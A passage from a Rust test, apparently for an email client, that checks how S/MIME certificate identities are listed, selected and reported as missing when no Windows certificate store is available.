    let alice = vietmail_smime::certificate_info(&fx("smime/alice.der")).unwrap().metadata;
    let names: Vec<&str> = candidates.iter().map(|c| c.handle.0.as_str()).collect();
    assert_eq!(names, ["alice", "bob"]);
    assert_eq!(candidates[0].metadata, alice);
    assert!(candidates[0].email_protection);
    w.h.exec(Command::SetSmimeIdentity { account: w.alice, handle: candidates[0].handle.clone() }).await;
    let QueryResult::OwnKeys { smime, .. } = w.h.query(Query::OwnKeys { account: w.alice }).await else { panic!() };
    assert_eq!(smime, Some(alice));

    // Without the Windows store: nothing listed, and why.
    let none = world_with_crypto(false, true).await;
    let QueryResult::OwnKeys { candidates, store_error, .. } = none.h.query(Query::OwnKeys { account: none.alice }).await
    else {
        panic!()
    };
    assert!(candidates.is_empty());
    assert_eq!(store_error, Some(ErrorCode::CryptoIdentityMissing));
}
